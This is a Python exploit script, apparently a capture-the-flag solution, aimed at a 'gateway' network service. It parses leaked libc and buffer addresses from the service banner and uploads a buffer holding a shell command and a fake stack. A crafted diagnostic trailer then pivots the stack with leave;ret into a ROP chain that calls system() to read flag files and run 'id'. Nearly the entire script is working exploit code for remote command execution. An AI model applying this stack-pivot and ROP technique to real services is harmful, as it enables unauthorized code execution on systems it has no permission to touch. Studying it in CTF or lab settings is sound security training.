import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk:
            break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def solve():
    host, port = get_target()
    print(f"[*] Connecting to {host}:{port}...")
    s = socket.socket()
    s.settimeout(5.0)
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    m_blob = re.search(r'operator_blob @ (0x[0-9a-fA-F]+)', banner)

    system_addr = int(m_sys.group(1), 16)
    blob_addr = int(m_blob.group(1), 16)
    libc_base = system_addr - 0x50d70

    pop_rdi = libc_base + 0x2a3e5
    ret = libc_base + 0x29139
    leave_ret = libc_base + 0x4da83

    print(f"[+] system:    {hex(system_addr)}")
    print(f"[+] blob:      {hex(blob_addr)}")
    print(f"[+] libc_base: {hex(libc_base)}")
    print(f"[+] leave_ret: {hex(leave_ret)}")

    # Command
    cmd = b"cat flag* /flag* flag.txt; id;\x00"
    cmd_addr = blob_addr + 0x10

    # Layout of operator_blob (512 bytes):
    # 0x00..0x0f: unused
    # 0x10..0x3f: command string
    # 0x100: fake stack
    blob_data = bytearray(512)
    blob_data[0x10:0x10+len(cmd)] = cmd

    # Fake stack starting at offset 0x100
    fake_rbp = blob_addr + 0x100
    rop_chain = [
        0,              # popped into RBP by leave
        ret,            # 16-byte stack alignment
        pop_rdi,        # pop rdi ; ret
        cmd_addr,       # pointer to cmd
        system_addr,    # system(cmd)
        libc_base + 0x455f0, # exit(0) (in case)
    ]
    rop_bytes = b"".join(p64(x) for x in rop_chain)
    blob_data[0x100:0x100+len(rop_bytes)] = rop_bytes

    # 1. Upload Palace
    print("[*] Uploading Palace into operator_blob...")
    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(b'512\n')
    recv_until(s, b'raw bytes:\n')
    s.sendall(bytes(blob_data))
    cfg_res = recv_until(s, b'gateway> ')
    print(f"[+] Config response: {cfg_res.decode('latin1', errors='replace')}")

    # 2. Ping
    print("[*] Triggering ping...")
    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'diagnostic_ping\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    # Trailer:
    # trailer[0..7]   = fake_rbp
    # trailer[8..15]  = leave_ret
    # trailer[16..23] = 0
    trailer = p64(fake_rbp) + p64(leave_ret) + p64(0)
    assert len(trailer) == 24
    s.sendall(trailer)

    # 3. Read output
    flushed = recv_until(s, b'pipeline flushed.\n')
    print(f"[+] Flushed: {flushed}")

    # Receive flag / output
    out = b""
    start = time.time()
    while time.time() - start < 4.0:
        try:
            s.settimeout(1.0)
            chunk = s.recv(4096)
            if not chunk:
                break
            out += chunk
            print(f"[!] RECEIVED: {chunk.decode('latin1', errors='replace')}")
        except socket.timeout:
            break
        except Exception as e:
            print(f"[-] Recv exc: {e}")
            break

    print(f"\n[+] Total received:\n{out.decode('latin1', errors='replace')}")
    s.close()

if __name__ == '__main__':
    solve()
